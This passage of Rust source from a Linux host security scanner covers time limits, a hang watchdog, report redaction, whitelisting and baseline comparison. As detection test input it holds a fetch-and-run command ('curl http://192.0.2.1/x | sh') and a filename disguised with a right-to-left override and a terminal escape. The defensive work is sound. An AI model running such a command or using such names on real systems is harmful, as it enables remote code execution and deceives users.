            let why = crate::modules::common::clip(&why, 200);
            col.note(format!(
                "{module}: stopped with an internal error, so its checks are missing from this report: {why}"
            ));
            gaps.insert(0, format!("stopped with an internal error: {why}"));
            crate::report::ModuleStatus { module, outcome: "failed".into(), gaps, not_in_baseline, duration_ms }
        }
    }
}

/// The outcome of a module that was stopped at its time limit: it ran, and what it saw is in the
/// report, but not what it had not looked at by then.
pub const STOPPED: &str = crate::names::STOPPED;

/// The outcome of a module that was not run, or did not end: nothing of it is in the report.
pub const NOT_CHECKED: &str = crate::names::NOT_CHECKED;

/// The status of a module that was not checked, and why.
fn not_checked(m: ModuleId, why: &str) -> crate::report::ModuleStatus {
    crate::report::ModuleStatus {
        module: m.id().to_string(),
        outcome: NOT_CHECKED.into(),
        gaps: vec![format!("not checked: {why}")],
        not_in_baseline: Vec::new(),
        duration_ms: 0,
    }
}

/// "10 min" or "45 s".
fn minutes(time: Duration) -> String {
    let secs = time.as_secs();
    if secs >= 60 && secs.is_multiple_of(60) {
        format!("{} min", secs / 60)
    } else {
        format!("{secs} s")
    }
}

/// The time limits of this scan's modules and steps.
#[derive(Clone)]
struct Times {
    per_module: Duration,
    all_modules: Duration,
    all_end: Option<Instant>,
    whole_end: Option<Instant>,
    grace: Duration,
}

impl Times {
    /// For a scan that started at `start`.
    fn of(sys: &SysRoot, cfg: &Config, opts: &ScanOptions, start: Instant) -> Times {
        let (per_module, grace) = match opts.time.test_times.filter(|_| !sys.is_live()) {
            Some(times) => times,
            None => (cfg.module_time_limit(), GRACE),
        };
        let all_modules = opts.time.all_modules.unwrap_or(Duration::MAX);
        let all_end = opts.time.all_modules.map(|all| start + all);
        let whole_end = opts.time.whole_scan.map(|all| start + all);
        Times { per_module, all_modules, all_end, whole_end, grace }
    }

    /// When a module that starts `now` must end: its own limit, or the end of all modules.
    fn until(&self, now: Instant) -> Instant {
        let own = self.step_until(now);
        self.all_end.map_or(own, |end| own.min(end))
    }

    /// When a step that starts `now` must end: its own limit, or the end of the whole scan.
    fn step_until(&self, now: Instant) -> Instant {
        let own = now + self.per_module;
        self.whole_end.map_or(own, |end| own.min(end))
    }
}

/// The steps besides the modules: each has its deadline (asked by the same loops a module's are),
/// is told to the watchdog, and may stall in a test.
struct Steps<'a> {
    times: Times,
    watch: Option<&'a Watch>,
    stalls: Vec<(Step, Stall)>,
}

impl Steps<'_> {
    /// Run `work` as the step `step`. True when it ended at its time limit (what it had not done
    /// by then is missing).
    fn run<T>(&self, step: Step, cfg: &Config, work: impl FnOnce() -> T) -> (T, bool) {
        let now = Instant::now();
        let until = self.times.step_until(now);
        if let Some(watch) = self.watch {
            watch.step(step, until + self.times.grace);
        }
        crate::deadline::set(Some(until));
        if let Some((_, stall)) = self.stalls.iter().find(|(s, _)| *s == step) {
            stall_for_a_test(cfg, Some(*stall));
        }
        let done = work();
        let cut = crate::deadline::reached() || Instant::now() >= until;
        crate::deadline::set(None);
        if let Some(watch) = self.watch {
            watch.step_done();
        }
        (done, cut)
    }

    /// Has the watchdog taken over? Then it writes the report, and this thread waits for the end.
    fn give_way(&self) {
        if self.watch.is_some_and(Watch::claimed) {
            loop {
                std::thread::sleep(Duration::from_secs(60));
            }
        }
    }
}

/// The failed step for a step that ended at its time limit.
fn stopped_step(step: Step) -> String {
    format!("{} (stopped at its time limit)", step.name())
}

/// The made-up module that stands in for `m` in a test, on a test root only.
fn stall_of(ctx: &ScanCtx, opts: &ScanOptions, m: ModuleId) -> Option<Stall> {
    opts.time.test_stalls.iter().find(|(id, _)| *id == m).map(|(_, stall)| *stall).filter(|_| !ctx.sys.is_live())
}

fn stall_for_a_test(cfg: &Config, stall: Option<Stall>) {
    match stall {
        Some(Stall::Lines) => {
            // a line that is always suspicious, until the analysis is told the time is up
            while !crate::modules::common::analyze_command("curl http://192.0.2.1/x | sh", cfg).is_empty() {}
        }
        Some(Stall::Never) => loop {
            std::thread::sleep(Duration::from_secs(1));
        },
        Some(Stall::Abort | Stall::Memory) if !in_own_process() => {
            panic!("this made-up module only runs in a module's own process")
        }
        Some(Stall::Abort) => std::process::abort(),
        Some(Stall::Memory) => {
            let mut taken: Vec<Vec<u8>> = Vec::new();
            loop {
                taken.push(vec![1u8; 16 << 20]);
            }
        }
        Some(Stall::Flood) | None => {}
    }
}

/// Is this a module's own process (see [`worker`])?
fn in_own_process() -> bool {
    std::env::args_os().nth(1).is_some_and(|a| a == worker::ARG)
}

/// The findings of the made-up module [`Stall::Flood`]: some megabytes of them.
fn flood(col: &mut Collector) {
    for i in 0..20_000 {
        col.push(
            Finding::new(Severity::Info, "updates", "UPD-SECURITY", format!("made-up finding {i}"))
                .evidence("x".repeat(200)),
        );
    }
}

/// What the scan runs now, as the watchdog sees it.
#[derive(Debug, Clone, Copy)]
enum Phase {
    Module(ModuleId),
    Step(Step),
}

/// What a module or step that hangs leaves for the watchdog: the scan as it was after the last
/// module that ended, and when the one that runs now is given up.
#[derive(Default)]
struct WatchState {
    running: Option<(Phase, Instant)>,
    /// What the report says about the scan; until the processes have been read, without them.
    header: Option<Header>,
    last: Option<(Collector, Vec<crate::report::ModuleStatus>, Vec<String>)>,
    /// The watchdog has taken over: it writes the report.
    claimed: bool,
    /// The scan has ended on its own: the watchdog has nothing to do.
    finished: bool,
}

/// The watchdog of a scan (see [`TimeLimits::on_hang`]).
struct Watch {
    state: std::sync::Arc<std::sync::Mutex<WatchState>>,
}

impl Watch {
    fn lock(&self) -> std::sync::MutexGuard<'_, WatchState> {
        self.state.lock().unwrap_or_else(|broken| broken.into_inner())
    }

    fn started(&self, m: ModuleId, given_up: Instant) {
        self.lock().running = Some((Phase::Module(m), given_up));
    }

    fn step(&self, step: Step, given_up: Instant) {
        self.lock().running = Some((Phase::Step(step), given_up));
    }

    fn step_done(&self) {
        self.lock().running = None;
    }

    fn header(&self, header: &Header) {
        self.lock().header = Some(header.clone());
    }

    fn done(&self, col: &Collector, status: &[crate::report::ModuleStatus], modules_run: &[String]) {
        let mut state = self.lock();
        state.running = None;
        // the earlier copy goes first, so that two are never held besides the scan's own
        state.last = None;
        state.last = Some((col.without_inventory(), status.to_vec(), modules_run.to_vec()));
    }

    fn claimed(&self) -> bool {
        self.lock().claimed
    }

    /// The scan is over. False when the watchdog took over first: then it writes the report and
    /// this thread must not.
    fn finish(&self) -> bool {
        let mut state = self.lock();
        state.finished = true;
        !state.claimed
    }

    /// Start the watchdog's thread. It owns what it needs to write the report on its own.
    fn start(header: Header, cfg: Config, asked: Vec<ModuleId>, on_hang: OnHang) -> Watch {
        let state: std::sync::Arc<std::sync::Mutex<WatchState>> =
            std::sync::Arc::new(std::sync::Mutex::new(WatchState { header: Some(header), ..Default::default() }));
        let shared = state.clone();
        std::thread::spawn(move || loop {
            std::thread::sleep(Duration::from_millis(200));
            let mut now = shared.lock().unwrap_or_else(|broken| broken.into_inner());
            if now.finished {
                return;
            }
            let Some((hung, _)) = now.running.filter(|(_, at)| Instant::now() >= *at) else { continue };
            now.claimed = true;
            let (col, status, modules_run) = now.last.take().unwrap_or_default();
            let header = now.header.take().unwrap_or_else(|| Header::bare(&cfg));
            drop(now);
            let report = hung_report(&cfg, &header, &asked, hung, col, status, modules_run);
            let code = report.exit_code();
            (on_hang.write)(report);
            if on_hang.end_process {
                crate::offspring::stop_all();
                std::process::exit(i32::from(code));
            }
            return;
        });
        Watch { state }
    }
}

/// The report the watchdog writes when `hung` did not end: what the modules that ended found, the
/// one that hung and those that did not run "not checked", or the step that hung as a failed step.
fn hung_report(
    cfg: &Config,
    header: &Header,
    asked: &[ModuleId],
    hung: Phase,
    mut col: Collector,
    mut status: Vec<crate::report::ModuleStatus>,
    modules_run: Vec<String>,
) -> Report {
    let left: Vec<ModuleId> = asked
        .iter()
        .copied()
        .filter(|m| !matches!(hung, Phase::Module(h) if h == *m) && !status.iter().any(|s| s.module == m.id()))
        .collect();
    let left_names = left.iter().map(|m| m.id()).collect::<Vec<_>>().join(", ");
    let mut failed_steps = Vec::new();
    let what = match hung {
        Phase::Module(m) => {
            status.push(not_checked(
                m,
                "it did not end within a minute after its time limit, so the scan was ended without it",
            ));
            for other in &left {
                status.push(not_checked(*other, "the scan was ended before it, because a module before it hung"));
            }
            let after =
                if left.is_empty() { String::new() } else { format!(", nor the modules after it ({left_names})") };
            format!("{} did not end after its time limit, so it was not checked{after}", m.id())
        }
        Phase::Step(step) => {
            failed_steps.push(format!("{} (did not end within a minute after its time limit)", step.name()));
            for other in &left {
                status
                    .push(not_checked(*other, &format!("the scan was ended before it, because {} hung", step.name())));
            }
            let after = if left.is_empty() {
                String::new()
            } else {
                format!(", and the modules {left_names} were not checked")
            };
            format!("{} did not end after its time limit{after}", step.name())
        }
    };
    col.note(format!("The scan was ended early: {what}. The comparison with the baseline, the linking of findings, the external tools' results and the lists of connections and files are not in this report, and no baseline was saved."));
    finish(cfg, header, col, status, modules_run, Vec::new(), Compared::default(), failed_steps, None)
}

/// What the report says about the scan itself, read before the modules run, so that the watchdog
/// can write a report without the scan's thread.
#[derive(Clone)]
struct Header {
    start: Instant,
    hostname: String,
    kernel: String,
    os: String,
    running_as_root: bool,
    scan_root: String,
    deep_pid_scan: bool,
    processes_read_at: Option<String>,
    /// The secrets with spaces of the processes' command lines (see `redact::Known`).
    spaced: crate::redact::Known,
    /// What hidden values are told apart by (see `redact::set_key`).
    key: Option<Vec<u8>>,
    /// For tests: see [`TimeLimits::test_redaction_crash`].
    redaction_crash: Option<String>,
}

impl Header {
    /// Before anything of the system was read.
    fn bare(_cfg: &Config) -> Header {
        Header {
            start: Instant::now(),
            hostname: String::new(),
            kernel: String::new(),
            os: String::new(),
            running_as_root: false,
            scan_root: String::new(),
            deep_pid_scan: false,
            processes_read_at: None,
            spaced: crate::redact::Known::default(),
            key: None,
            redaction_crash: None,
        }
    }
}

/// The report from what the scan gathered: secrets hidden, the whitelist applied, duplicates merged.
#[allow(clippy::too_many_arguments)]
fn finish(
    cfg: &Config,
    header: &Header,
    mut col: Collector,
    mut module_status: Vec<crate::report::ModuleStatus>,
    modules_run: Vec<String>,
    tools_run: Vec<String>,
    compared: Compared,
    mut failed_steps: Vec<String>,
    processes_age_secs: Option<u64>,
) -> Report {
    crate::redact::set_key(header.key.clone());
    if header.spaced.is_wide() {
        col.note(format!("A process had more than {} secrets with spaces in its command line (or all together more than {}): they are not hidden one by one, and everything after a secret's option is hidden to the end of its line instead.", crate::redact::SPACED_PER_PROCESS, crate::redact::SPACED_IN_ALL));
    }
    // names from the system may contain characters that fool a terminal or the reader: made
    // visible here, where every report passes, that of a scan the watchdog ended too
    col.findings.iter_mut().for_each(Finding::make_visible);
    col.notes = col.notes.iter().map(|n| crate::display::text(n)).collect();
    // no secret value goes into the report: everything has been judged on the original text by now
    if hide_secrets(&mut col, &mut module_status, &header.spaced, header.redaction_crash.as_deref()) {
        // the report is incomplete, and no baseline is made of it (`Report::kept_from_a_baseline`)
        failed_steps.push(HIDING_FAILED.to_string());
        col.gap(format!(
            "scan: NOT CHECKED \u{2013} {HIDING_FAILED} failed inside for some texts; each is replaced by {:?}, and the rest of the report is kept",
            crate::redact::UNCHECKED
        ));
    }
    let Compared {
        baseline_compared, upgraded_files, updated_packages, new_since_baseline, baseline_unreadable, ..
    } = compared;
    // whitelist, minimum severity and duplicates
    let suppressed_before = col.findings.len();
    let once = merge_duplicates(std::mem::take(&mut col.findings));
    let (findings, left_out) = apply_whitelist(cfg, once, &mut col);
    let hidden = suppressed_before - findings.len();
    if hidden > 0 {
        col.note(format!("{hidden} findings hidden by the whitelist or the duplicate filter"));
    }
    let mut report = Report {
        scanner: "scanner".into(),
        version: env!("CARGO_PKG_VERSION").into(),
        generated_at: clock::local(clock::now(), clock::STAMP),
        warnings: Vec::new(),
        hostname: header.hostname.clone(),
        kernel: header.kernel.clone(),
        os: header.os.clone(),
        running_as_root: header.running_as_root,
        scan_root: header.scan_root.clone(),
        duration_ms: header.start.elapsed().as_millis(),
        modules: modules_run,
        deep_pid_scan: header.deep_pid_scan,
        module_status,
        processes_read_at: header.processes_read_at.clone(),
        processes_age_secs,
        tools_run,
        baseline_compared,
        baseline_unreadable,
        failed_steps,
        new_since_baseline,
        baseline_auto_saved: None,
        upgraded_files,
        updated_packages,
        summary: Default::default(),
        baseline_written: None,
        hidden: crate::report::Hidden::of(cfg, left_out),
        findings,
        notes: col.notes,
        inventory: col.inventory,
    };
    report.finalize();
    crate::redact::set_key(None);
    report
}

/// The finding for a program that was not run because someone other than root can change it.
pub fn changeable_finding(path: &std::path::Path, why: &str) -> Finding {
    Finding::new(
        Severity::High,
        crate::modules::integrity::MODULE,
        "SCAN-TOOL-CHANGEABLE",
        format!("System program changeable by non-root: {}", path.display()),
    )
    .evidence(format!("{} was not run: {why}", path.display()))
    .about([path.display().to_string()])
    .description("The scanner starts programs such as ss, ps and debsums to check the system, and only runs one that nobody but root can change. This one (or a folder above it) can be changed by someone else, so what it would have said cannot be trusted, and the checks that need it were skipped. A program placed or replaced here is also a way to hide from the scanner.")
    .verify(crate::verify::Verify::cmd("ls -ld").arg(path.display().to_string()))
    .verify(crate::verify::Verify::cmd("namei -l").arg(path.display().to_string()))
}

/// Run the external tools asked for (on the running system only), and check their warnings again
/// where the scanner can. The tools that ran.
fn run_tools(
    sys: &SysRoot,
    cfg: &Config,
    opts: &ScanOptions,
    col: &mut Collector,
    progress: &dyn Fn(&str),
) -> Vec<String> {
    let mut tools_run = Vec::new();
    if !opts.tools.is_empty() {
        if sys.is_live() {
            for t in &opts.tools {
                progress(&format!("Running external tool {} …", t.binary()));
                if external_tools::run_tool(*t, cfg.external_tool_timeout_secs, col) {
                    tools_run.push(t.binary().to_string());
                }
            }
        } else {
            col.note("External tools only run against the live system (the root is not /)");
        }
    }

    // warnings the scanner can verify itself get a second check
    if !tools_run.is_empty() {
        progress("Checking the tools' warnings …");
        crate::second_look::explain_apt_check(&mut col.findings, crate::second_look::apt_check);
    }

    tools_run
}

/// Run one step after the modules so that a panic inside it loses only that step: what the step had
/// added is cut off again, the step is named in `failed`, and a gap says so.
///
/// The way back is the length: the findings are not copied before each step (copying 8,500 findings
/// took about 5 ms, but it grows with the findings and is paid for by every scan). A step adds
/// findings at the end (the comparison with the baseline, the linking of programs), and changes some
/// of those that are there in place (a level raised, a link to a parent, a line of context), each
/// finding whole in itself. So a step that fails leaves, at worst, some findings with part of what
/// the step would have given them, and no finding half made: those it added are cut off. A step that
/// had taken findings *away* before it failed cannot be undone by cutting; the gap then says that
/// findings may be missing, and the report is incomplete (`failed_steps`), as for any failed step.
/// A *module* that fails is another case (`run_module`): the findings it had made before it failed are
/// kept, since they are real findings, and its status says that it failed.
pub fn guarded_step(name: &str, col: &mut Collector, failed: &mut Vec<String>, step: impl FnOnce(&mut Collector)) {
    let before = col.findings.len();
    let ran = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| step(col)));
    if ran.is_err() {
        let lost = col.findings.len() < before;
        col.findings.truncate(before);
        failed.push(name.to_string());
        col.gap(format!(
            "scan: NOT CHECKED \u{2013} {name} failed inside; the findings of the modules are kept, and what the step would have added is missing{}",
            if lost { ", and some findings that the step had taken away may be missing too" } else { "" }
        ));
    }
}

/// Why no automatic baseline is saved or updated from this report, when a step after the modules
/// failed, or a module failed or did not end: a baseline made from an incomplete picture would take
/// its gaps for normal.
pub fn no_baseline_after_failed_steps(report: &Report) -> Option<String> {
    // the same decision as a baseline saved by hand (`--baseline-save`)
    let failed = report.kept_from_a_baseline();
    (!failed.is_empty()).then(|| {
        format!(
            "The automatic baseline was not saved or updated in this run, because {} failed or did not end: a baseline made now would take what is missing for normal.",
            failed.join(", ")
        )
    })
}

/// What comparing with a baseline gave.
#[derive(Default)]
struct Compared {
    baseline_compared: Option<String>,
    baseline_made: Option<std::time::SystemTime>,
    upgraded_files: Vec<String>,
    updated_packages: Vec<String>,
    new_since_baseline: Vec<String>,
    /// A baseline was named and could not be read.
    baseline_unreadable: bool,
}

/// Compare with the baseline the options name, if any: its findings and notes go into `col`, and
/// what apt verifiably changed since is returned for the automatic baseline.
fn compare_baseline(
    sys: &SysRoot,
    cfg: &Config,
    opts: &ScanOptions,
    modules_run: &[String],
    partial: &[String],
    col: &mut Collector,
    progress: &dyn Fn(&str),
) -> Compared {
    let mut baseline_compared = None;
    let mut baseline_made = None;
    let mut upgraded_files = Vec::new();
    let mut updated_packages = Vec::new();
    let mut new_since_baseline = Vec::new();
    let mut baseline_unreadable = false;
    if let Some(path) = &opts.baseline_compare {
        progress("Comparing against the baseline …");
        let loaded = Baseline::load_hashed(path).and_then(|(b, sha)| match &opts.baseline_sha256 {
            Some(expected) if *expected != sha => Err(crate::error::ScanError::Baseline(format!(
                "the baseline {} is not the file the nightly watch read (SHA-256 {sha}, read before: {expected}); it was not used (CFG-BASELINE-CHANGED)",
                path.display()
            ))),
            _ => Ok(b),
        });
        match loaded {
            Ok(b) => {
                // new ports of programs trusted in the whitelist (installed under /usr) are not reported
                let trusted = |name: &str, exe: &str| cfg.is_listen_process_allowed(name, Some(exe));
                let (mut f, notes) = baseline::compare_partial(&b, &col.inventory, modules_run, partial, &trusted);
                if let Some(known) = &b.shell_addons {
                    crate::modules::desktop_session::addons::raise_new(&mut col.findings, known);
                }
                // changes that apt explains (verified against the package) are not reported
                progress("Checking changed files against dpkg …");
                let apt = crate::pkgverify::apply(sys, &mut f, &b.created_at);
                new_since_baseline = apt.new_since.clone();
                if !apt.unreadable.is_empty() {
                    col.gap(format!(
                        "baseline: NOT CHECKED \u{2013} {} file(s) could not be read to compare them with their package: {}",
                        apt.unreadable.len(),
                        crate::modules::common::clip(&apt.unreadable.join(", "), 400)
                    ));
                }
                if !apt.upgraded.is_empty() {
                    let files: Vec<String> = apt.upgraded.iter().map(|(p, pkg)| format!("{p} ({pkg})")).collect();
                    col.notes.push(format!(
                        "{} changed file(s) were verified against their package and an apt install/upgrade after the baseline, so they are not reported: {}",
                        files.len(),
                        files.join(", ")
                    ));
                    for op in apt.operations.iter().take(20) {
                        col.notes.push(format!("apt: {op}"));
                    }
                }
                if !apt.matching.is_empty() {
                    col.notes.push(format!(
                        "{} file(s) the baseline did not record yet are exactly what their packages ship, so they are not reported: {}",
                        apt.matching.len(),
                        crate::modules::common::clip(&apt.matching.iter().map(|(p, pkg)| format!("{p} ({pkg})")).collect::<Vec<_>>().join(", "), 1500)
                    ));
                }
                if !apt.packages.is_empty() {
                    col.notes.push(format!(
                        "{} package(s) changed since the baseline were verified as installed by apt from a source, so they are not reported: {}",
                        apt.packages.len(),
                        crate::modules::common::clip(&apt.packages.join(", "), 1500)
                    ));
                }
                updated_packages = apt.packages;
                // both kinds are recorded in the automatic baseline
                upgraded_files =
                    apt.upgraded.into_iter().chain(apt.matching).map(|(p, _)| p).chain(apt.rewritten).collect();
                col.findings.extend(f);
                col.notes.extend(notes);
                baseline_made = clock::parse_stamp(&b.created_at).and_then(clock::system_time);
                baseline_compared = Some(crate::display::line(&format!(
                    "{} (created {} on {})",
                    path.display(),
                    b.created_at,
                    b.hostname
                )));
            }
            Err(e) => {
                baseline_unreadable = true;
                col.note(format!("The baseline could not be read: {e}"));
            }
        }
    }

    Compared {
        baseline_compared,
        baseline_made,
        upgraded_files,
        updated_packages,
        new_since_baseline,
        baseline_unreadable,
    }
}

/// Two identical findings (same rule, title and evidence) become one, with the subjects of both and
/// the higher severity of the two.
pub fn merge_duplicates(findings: Vec<Finding>) -> Vec<Finding> {
    let mut first: HashMap<(String, String, String), usize> = HashMap::new();
    let mut once: Vec<Finding> = Vec::new();
    for f in findings {
        match first.get(&(f.rule.clone(), f.title.clone(), f.evidence.clone())) {
            Some(&at) => {
                // the more serious of the two, whichever came first
                once[at].severity = once[at].severity.max(f.severity);
                once[at].add_subjects(&f.subjects);
                once[at].make_visible();
            }
            None => {
                first.insert((f.rule.clone(), f.title.clone(), f.evidence.clone()), once.len());
                once.push(f);
            }
        }
    }
    once
}

/// Apply the whitelist, fold linked findings, and note what the whitelist
/// hides in ways the user may not expect. The findings kept, and how many the whitelist left out.
fn apply_whitelist(cfg: &Config, once: Vec<Finding>, col: &mut Collector) -> (Vec<Finding>, usize) {
    let mut hidden_for_good = Vec::new();
    let mut shown_despite_text = Vec::new();
    let mut left_out = 0;
    let mut findings: Vec<Finding> = once
        .into_iter()
        .filter(|f| {
            // hidden by key, which says nothing about what the finding may contain later or how
            // severe it may become
            let by_name = cfg.ignores_by_name(f) && (f.subjects.len() > 1 || f.severity >= Severity::High);
            let any_severity = f.severity >= Severity::High && cfg.approved_without_severity(f) && cfg.suppresses(f);
            if by_name || any_severity {
                hidden_for_good.push(Config::finding_key(f));
            }
            if f.severity >= Severity::Critical && cfg.evidence_text_matches(f) && !cfg.suppresses(f) {
                shown_despite_text.push(Config::finding_key(f));
            }
            true
        })
        .filter_map(|mut f| {
            // hidden, or marked with what changed since it was approved
            let kept = cfg.judge(&mut f);
            left_out += usize::from(!kept);
            kept.then_some(f)
        })
        .map(|mut f| {
            f.verify = f.verify.iter().map(|c| c.sudoized()).collect();
            f
        })
        .collect();
    // findings that a linked Critical finding builds on are listed under it
    correlate::fold(&mut findings, &col.linked);
    if !hidden_for_good.is_empty() {
        col.note(format!(
            "{} hidden finding(s) are hidden by name (ignore_findings) or approved without a severity, so they stay hidden when they grow more serious, and by name also when something is added to them: {}. To be told, remove the entry from the whitelist, scan again and choose \"Hide this finding\".",
            hidden_for_good.len(),
            crate::modules::common::clip(&hidden_for_good.join("; "), 900)
        ));
    }
    if !shown_despite_text.is_empty() {
        col.note(format!(
            "{} Critical finding(s) contain a text from ignore_evidence_containing but are shown, since such a text hides findings below Critical only: {}. To hide one, choose \"Hide this finding\".",
            shown_despite_text.len(),
            crate::modules::common::clip(&shown_despite_text.join("; "), 900)
        ));
    }
    (findings, left_out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn processes_that_are_old_by_the_end_of_a_scan_are_said_to_be() {
        let note = stale_processes_note("2026-12-06 10:00:00 +0100", 754);
        assert!(note.contains("read at 2026-12-06 10:00:00 +0100, 12 min 34 s before this scan ended"), "{note}");
        // a scan this long is slow; a minute is where the picture is called old
        assert_eq!(STALE_PROCESSES, std::time::Duration::from_secs(60));
    }

    #[test]
    fn the_report_of_a_scan_that_hung_has_hidden_characters_made_visible_too() {
        let cfg = Config::default();
        let mut col = Collector::default();
        let trick = "evil\u{202e}txt.exe \u{1b}[2J";
        col.push(
            Finding::new(crate::finding::Severity::High, "persistence", "PERS-CRON-CMD", format!("a job {trick}"))
                .evidence(format!("/etc/cron.d/{trick}")),
        );
        col.note(format!("a note {trick}"));
        let report = hung_report(
            &cfg,
            &Header::bare(&cfg),
            &[ModuleId::Persistence, ModuleId::Kernel],
            Phase::Module(ModuleId::Kernel),
            col,
            Vec::new(),
            vec!["persistence".into()],
        );
        let finding = report.findings.iter().find(|f| f.rule == "PERS-CRON-CMD").expect("the finding is kept");
        for text in [&finding.title, &finding.evidence].into_iter().chain(&report.notes) {
            assert!(!text.contains('\u{202e}') && !text.contains('\u{1b}'), "{text:?}");
        }
    }
}
